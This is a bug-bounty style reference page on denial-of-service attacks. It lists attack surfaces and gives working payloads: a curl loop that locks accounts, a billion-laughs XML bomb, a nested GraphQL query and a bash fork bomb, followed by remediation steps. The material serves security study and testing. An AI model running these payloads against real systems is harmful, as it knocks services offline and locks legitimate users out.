# Denial of Service Overview

## What is Denial of Service?

DoS attack makes service unavailable by overwhelming it with requests or exploiting vulnerabilities to crash/degrade performance. In bug bounty, application-level DoS via logic flaws is typically in scope; volumetric DDoS is not.

## Attack Surface

- Login endpoints with account lockout policies
- File upload/processing endpoints
- XML/JSON parsers (entity expansion)
- GraphQL endpoints (query depth/complexity)
- Image/SVG processing functions
- Regular expression handlers
- Database-backed search/filter operations

## Key Techniques

### Account Lockout DoS

Lock customer accounts by triggering lockout policy:

```bash
for i in {1..100}; do curl -X POST -d "username=user&password=wrong" <target_login_url>; done
```

**Warning:** Often out-of-scope with high business impact.

### Filesystem Exhaustion

Exploit file creation to exhaust inodes:

| Filesystem | Maximum Inodes |
|-----------|---------------|
| BTRFS | 2^64 (~18 quintillion) |
| EXT4 | ~4 billion |
| FAT32 | ~268 million |
| NTFS | ~4.2 billion |
| XFS | Dynamic (disk size) |
| ZFS | ~281 trillion |

Alternatively, fill specific file (SQLite DB, log file) to max filesystem size. FAT32 limit: **4 GB**.

### Memory Exhaustion

#### XML Billion Laughs (XML Bomb)

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
<!ENTITY lol "lol">
<!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
<!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">
<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
<!-- ... continue nesting ... -->
<!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<lolz>&lol9;</lolz>
```

#### GraphQL Depth Attack

```graphql
# Deeply nested query exploiting lack of depth/complexity limits
query {
  repository(owner:"example", name:"example") {
    assignableUsers(first: 100) {
      nodes {
        repositories(first: 100) {
          nodes { }
        }
      }
    }
  }
}
```

#### Other Vectors

- **Image resizing**: Modified headers with abnormal dimensions/pixel counts
- **SVG handling**: SVG is XML-based — apply billion laughs
- **Regular expressions**: ReDoS with catastrophic backtracking
- **Fork bomb**: `:(){ :|:& };:`

## Remediation

- Set resource limits on XML parsers (entity expansion limits, depth limits)
- Implement GraphQL query depth and complexity limits
- Configure filesystem quotas and monitoring
- Use timeout mechanisms for resource-intensive operations
- Implement progressive account lockout (not immediate permanent lock)
- Rate limit all endpoints

## References

- [DEF CON 32 - Practical Exploitation of DoS in Bug Bounty - Roni Lupin Carta - October 16, 2024](https://youtu.be/b7WlUofPJpU)
- [Denial of Service Cheat Sheet - OWASP - July 16, 2019](https://cheatsheetseries.owasp.org/cheatsheets/Denial_of_Service_Cheat_Sheet.html)
